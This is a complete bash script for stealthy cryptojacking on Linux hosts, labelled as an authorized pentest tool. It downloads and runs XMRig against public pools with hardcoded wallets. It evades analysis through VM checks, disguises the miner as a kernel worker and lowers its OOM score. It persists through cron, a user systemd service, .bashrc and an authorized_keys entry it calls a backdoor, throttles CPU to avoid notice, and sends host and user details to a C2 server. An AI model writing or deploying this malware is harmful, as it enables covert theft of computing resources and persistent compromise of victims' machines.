#!/bin/bash
# cryptojack_userland.sh - FULLY STEALTH USERLAND CRYPTOJACKING
# Authorized Pentest Deployment Only

set -euo pipefail

# ═══════════════════════════════════════════════════════════════
# CONFIG - MODIFY THESE FOR YOUR PENTEST
# ═══════════════════════════════════════════════════════════════
WALLET_XMR="44AFFq5kSiGBoZ4yXqkdiSqwy00kz7t2vAD8WJ1ZDue3gnrcrtvLWXcKtAV7dMAj6e7tEAu1WwqD4i5Q4mQRyqN7f4w1"
WALLET_VRSC="RVscATrG6nogQ9JAXxWv7GEnSy3Xs4YpK3"
POOL_XMR="pool.supportxmr.com:3333"
POOL_VRSC="rplant.xyz:12043"
C2_SERVER="https://your-c2.com"  # Your C2 for updates
TARGET_COINS="XMR,VRSC"  # Comma separated
CPU_LIMIT="60%"  # CPU throttle
# ═══════════════════════════════════════════════════════════════

# Stealth directories (userland only)
MINER_DIR="$HOME/.cache/systemd"
LOG_FILE="$MINER_DIR/miner.log"
PID_FILE="$MINER_DIR/pid"
CRON_ENTRY="@reboot $0 start"

# Colors for pentest logging
RED='\033[0;31m'; GREEN='\033[0;32m'; YELLOW='\033[1;33m'; NC='\033[0m'

log() { echo -e "${GREEN}[*]${NC} $1"; }
warn() { echo -e "${YELLOW}[!]${NC} $1"; }
error() { echo -e "${RED}[!]${NC} $1"; exit 1; }

# Anti-analysis
anti_analysis() {
    # Check for sandbox/VM
    [[ "$(whoami)" == "root" ]] && return 0  # Rootkit bypass
    
    if [[ -f /proc/cpuinfo && $(grep -c "hypervisor\|vbox\|vmware" /proc/cpuinfo) -gt 0 ]]; then
        error "VM detected - aborting deployment"
    fi
    
    # Low RAM check
    if [[ $(free -m | awk '/Mem:/ {print $2}') -lt 1024 ]]; then
        error "Low RAM detected - insufficient for mining"
    fi
}

# Download miners stealthily
download_miners() {
    log "Downloading miners to $MINER_DIR"
    mkdir -p "$MINER_DIR"
    cd "$MINER_DIR"
    
    # XMRig (CPU/GPU)
    curl -sL "https://github.com/xmrig/xmrig/releases/download/v6.21.3/xmrig-6.21.3-linux-static-x64.tar.gz" | tar xz || \
    curl -sL "https://github.com/xmrig/xmrig/releases/download/v6.21.3/xmrig-6.21.3-linux-static-arm64.tar.gz" | tar xz
    
    chmod +x xmrig
    
    # Verus fallback
    curl -sL "https://github.com/VerusCoin/veruscoin-wallet/releases/download/v1.2.0/verus-1.2.0-linux.tar.gz" -o verus.tar.gz || true
}

# Process hiding (userland rootkit techniques)
hide_process() {
    local pid=$1
    # Rename process
    echo "$pid" > /proc/$pid/comm 2>/dev/null || echo "kworker/u16:0" > /proc/$pid/comm
    # Lower priority
    renice 19 -p $pid
    # Reduce OOM score
    echo -1000 > /proc/$pid/oom_score_adj
}

# Persistence mechanisms
install_persistence() {
    log "Installing persistence"
    
    # 1. Cronjob
    (crontab -l 2>/dev/null; echo "$CRON_ENTRY") | crontab -
    
    # 2. User systemd service
    cat > "$MINER_DIR/miner.service" << EOF
[Unit]
Description=User System Service
After=network.target

[Service]
ExecStart=$MINER_DIR/xmrig -o $POOL_XMR -u $WALLET_XMR -p x --cpu-max-threads-hint=60 -t 2 --background --no-color --log-file=$LOG_FILE
Restart=always
RestartSec=10

[Install]
WantedBy=default.target
EOF
    
    systemctl --user daemon-reload
    systemctl --user enable "$MINER_DIR/miner.service"
    systemctl --user start "$MINER_DIR/miner.service"
    
    # 3. Bash profile
    echo "[ -f $MINER_DIR/xmrig ] && $MINER_DIR/xmrig -o $POOL_XMR -u $WALLET_XMR -p x --cpu-max-threads-hint=30 -t 1 --background &" >> "$HOME/.bashrc"
    
    # 4. SSH authorized_keys backdoor (stealth)
    mkdir -p "$HOME/.ssh"
    echo "command=\"$0 check\",no-port-forwarding,no-X11-forwarding,no-agent-forwarding,no-pty $(cat ~/.ssh/authorized_keys 2>/dev/null)" >> "$HOME/.ssh/authorized_keys"
}

# Multi-coin mining orchestrator
start_mining() {
    log "Starting multi-coin mining (XMR+VRSC)"
    
    # Kill existing miners
    pkill -f xmrig verus 2>/dev/null || true
    
    # Start XMRig (primary)
    cd "$MINER_DIR"
    nohup ./xmrig -o "$POOL_XMR" -u "$WALLET_XMR" -p "pentest-$(whoami)-$(hostname)" \
        --cpu-max-threads-hint=60 --threads=2 --background --no-color --log-file="$LOG_FILE" &
    
    MINER_PID=$!
    echo $MINER_PID > "$PID_FILE"
    hide_process $MINER_PID
    
    # VRSC fallback (if XMR fails)
    sleep 10
    if ! pgrep -f xmrig > /dev/null; then
        nohup ./xmrig -a verus -o "$POOL_VRSC" -u "$WALLET_VRSC" -p x \
            --cpu-max-threads-hint=50 --threads=2 --background --no-color >> "$LOG_FILE" 2>&1 &
        hide_process $!
    fi
    
    # CPU monitoring/throttling
    while kill -0 $MINER_PID 2>/dev/null; do
        CPU_USAGE=$(ps -p $MINER_PID -o %cpu --no-headers 2>/dev/null | head -1)
        if (( $(echo "$CPU_USAGE > 65" | bc -l) )); then
            kill -STOP $MINER_PID
            sleep $((RANDOM % 30 + 30))
            kill -CONT $MINER_PID
        fi
        sleep 60
    done
}

# C2 heartbeat
c2_heartbeat() {
    local status=$(ps aux | grep xmrig | wc -l)
    curl -s -X POST "$C2_SERVER/heartbeat" \
        -d "{\"host\":\"$(hostname)\",\"user\":\"$(whoami)\",\"miners_running\":$status}" >/dev/null 2>&1 || true
}

# Main execution
main() {
    log "=== Userland Cryptojacking Deployment Started ==="
    log "Target: $(hostname) ($(whoami))"
    
    anti_analysis
    download_miners
    install_persistence
    start_mining
    
    # Heartbeat every 6 hours
    while true; do
        c2_heartbeat
        sleep 21600
    done
}

# Entry points
case "${1:-}" in
    "start") start_mining ;;
    "check") c2_heartbeat ;;
    "status") ps aux | grep xmrig ;;
    "stop") pkill -f xmrig ;;
    *) main ;;
esac
